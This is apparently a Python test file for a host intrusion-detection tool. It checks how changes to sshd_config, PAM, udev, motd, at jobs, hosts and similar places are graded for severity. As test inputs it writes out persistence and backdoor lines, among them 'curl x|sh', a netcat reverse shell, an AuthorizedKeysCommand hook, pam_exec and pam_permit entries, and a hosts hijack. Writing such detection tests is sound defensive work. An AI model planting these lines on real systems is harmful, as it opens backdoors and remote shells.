"""v0.1.0 · W0/W6 · persistencias que no vigilaba ningún grupo de integridad.

Revisión del código (2026-12-07): ni las unidades systemd de usuario, ni /etc/update-motd.d, PAM (configuración y
módulos), udev, módulos del kernel, at/anacron, sshd_config (AuthorizedKeysCommand), nsswitch, initramfs, los
dotfiles de cuentas no root ni /etc/hosts se vigilaban. Cada lugar va en un grupo NUEVO, para que al actualizar sus
ficheros se adopten con un aviso único en lugar de salir como «nuevos», y cada grupo tiene su gravedad.
Corre con:  python -m unittest discover -s tests
"""
import shutil  # noqa: E402
import os

os.environ["ARX_LANG"] = "es"

import hashlib  # noqa: E402
import sys  # noqa: E402
import tempfile  # noqa: E402
import unittest  # noqa: E402
from unittest import mock  # noqa: E402

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "src"))

from arx.modules import cfgsem, events, integrity, proposals  # noqa: E402


def change(group, before, after):
    b = cfgsem.analyze(group, before) if before is not None else None
    a = cfgsem.analyze(group, after) if after is not None else None
    return cfgsem.classify(group, b, a)


class Groups(unittest.TestCase):
    def test_every_new_place_is_its_own_group(self):
        for g in ("systemd_user", "motd", "pam", "pam_modules", "udev", "kmod_conf", "at_jobs", "anacron",
                  "sshd_config", "nss", "initramfs", "user_shell_init", "hosts"):
            self.assertIn(g, integrity.GROUP_NAMES)
            self.assertIn(g, integrity.groups())

    def test_an_upgraded_base_adopts_them_instead_of_calling_them_new(self):
        old_meta = {"integrity_groups": ["passwd", "sudoers", "cron", "systemd"]}
        self.assertNotIn("motd", integrity.known_groups(old_meta))
        self.assertNotIn("motd", integrity.known_groups({}))  # una base anterior a meta.integrity_groups

    def test_new_files_in_those_directories_are_seen_at_once(self):
        for d in ("/etc/update-motd.d", "/etc/pam.d", "/etc/udev/rules.d", "/etc/modprobe.d",
                  "/etc/ssh/sshd_config.d", "/etc/systemd/user"):
            self.assertIn(d, events._WHOLE)


class Severity(unittest.TestCase):
    def test_an_ssh_backdoor_of_one_line_is_critical(self):
        self.assertEqual(change("sshd_config", "Port 22\n", "Port 22\nAuthorizedKeysCommand /tmp/k %u\n").sev, "crit")
        self.assertEqual(change("sshd_config", "Port 22\n", "Port 22\nPermitRootLogin yes\n").sev, "high")
        self.assertEqual(change("sshd_config", "Port 22\n", "Port 22\nClientAliveInterval 60\n").sev, "med")

    def test_pam_that_runs_commands_or_accepts_anything_is_critical(self):
        base = "auth required pam_unix.so\n"
        self.assertEqual(change("pam", base, base + "auth optional pam_exec.so /tmp/x\n").sev, "crit")
        self.assertEqual(change("pam", base, "auth sufficient pam_permit.so\n" + base).sev, "crit")
        self.assertEqual(change("pam", base, base + "auth optional /tmp/evil.so\n").sev, "crit")
        self.assertEqual(change("pam", base, base + "session optional pam_motd.so\n").sev, "med")

    def test_a_new_or_replaced_pam_module_is_critical(self):
        for group in ("pam_modules", "pam_modules_local"):
            self.assertEqual(change(group, None, b"\x7fELF...").sev, "crit")
            self.assertEqual(change(group, b"\x7fELF-a", b"\x7fELF-b").sev, "crit")

    def test_a_command_on_kernel_module_load_is_critical(self):
        self.assertEqual(change("kmod_conf", "", "install usb_storage /tmp/x\n").sev, "crit")
        self.assertEqual(change("kmod_conf", "", "rootkit\n").sev, "high")

    def test_device_rules_that_run_commands_are_high(self):
        self.assertEqual(change("udev", "", 'ACTION=="add", RUN+="/tmp/x"\n').sev, "high")
        self.assertEqual(change("udev", "", 'SUBSYSTEM=="net", NAME="eth9"\n').sev, "med")

    def test_login_and_boot_scripts(self):
        self.assertEqual(change("motd", "#!/bin/sh\necho hola\n", "#!/bin/sh\necho hola\n/usr/local/bin/x\n").sev,
                         "high")
        # descargar y ejecutar (o abrir un canal hacia fuera) en algo que se ejecuta solo: crítico (señuelo, B83)
        self.assertEqual(change("motd", "#!/bin/sh\necho hola\n", "#!/bin/sh\necho hola\ncurl x|sh\n").sev, "crit")
        self.assertEqual(change("initramfs", "", "copy_exec /tmp/x\n").sev, "high")
        self.assertEqual(change("nss", "passwd: files\n", "passwd: files evil\n").sev, "high")
        self.assertEqual(change("user_shell_init", "alias ll='ls -l'\n", "alias ll='ls -l'\nsh -i\n").sev, "med")
        self.assertEqual(change("hosts", "127.0.0.1 localhost\n", "127.0.0.1 localhost\n6.6.6.6 deb.debian.org\n").sev,
                         "med")
        self.assertEqual(change("at_jobs", None, "nc -e /bin/sh 1.2.3.4 9\n").sev, "crit")    # un canal hacia fuera
        self.assertEqual(change("at_jobs", None, "/usr/local/bin/report\n").sev, "high")
        self.assertEqual(change("anacron", "", "1 5 job /tmp/x\n").sev, "high")

    def test_a_user_unit_is_persistence_without_root(self):
        unit = "[Service]\nExecStart=/home/ana/.x\n"
        self.assertEqual(change("systemd_user", None, unit).sev, "high")


class ArxOwnSshDropIn(unittest.TestCase):
    """Aplicar una propuesta SSH aprobada por el dueño no puede salir como ataque ahora que sshd_config se vigila."""

    def setUp(self):
        _arx_env = mock.patch.dict(os.environ)  # lo que esta prueba cambie del entorno se devuelve al acabar
        _arx_env.start()
        self.addCleanup(_arx_env.stop)
        d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, d, True)
        os.environ["ARX_STATE_DIR"] = os.path.join(d, "s")
        os.environ["ARX_CONFIG_DIR"] = os.path.join(d, "c")
        self.path = os.path.join(d, "00-arx-hardening.conf")
        p = mock.patch.object(proposals, "SSHD_DROPIN", self.path)
        p.start()
        self.addCleanup(p.stop)

    def test_the_drop_in_is_registered_and_forgotten(self):
        proposals._write_dropin(["PasswordAuthentication no"])
        with open(self.path, "rb") as f:
            self.assertEqual(integrity.own_artifacts()[self.path], hashlib.sha256(f.read()).hexdigest())
        proposals._write_dropin([])
        self.assertNotIn(self.path, integrity.own_artifacts())
        self.assertFalse(os.path.exists(self.path))


if __name__ == "__main__":
    unittest.main()
